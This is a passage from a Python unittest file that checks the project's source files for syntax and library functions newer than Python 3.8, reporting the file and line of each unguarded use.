            with self.subTest(f.name):
                ast.parse(f.read_text("utf-8"), str(f), feature_version=(3, 8))
                self.assertEqual(fstring_reuse(f), [], f"{f.name}: f-string reusing its quote (Python 3.12+)")

    def test_funciones_modernas(self):
        import re
        for f in self.FILES:
            if f.name in ("engine.py", "cleaner.py"):
                continue
            text = f.read_text("utf-8")
            for pat, ver in NEWER.items():
                if f.name == "test_omnis.py" and pat.startswith(r"\.remove"):
                    continue
                for m in re.finditer(pat, text, re.M):
                    line = text[:m.start()].count("\n") + 1
                    ctx = text[max(0, m.start() - 200):m.start()]
                    if "try:" in ctx[-120:] or "hasattr" in ctx or "version_info" in ctx:
                        continue   # guarded
                    self.fail(f"{f.name}:{line} needs Python {ver}: {m.group(0)!r}")


if __name__ == "__main__":
    unittest.main(verbosity=1)
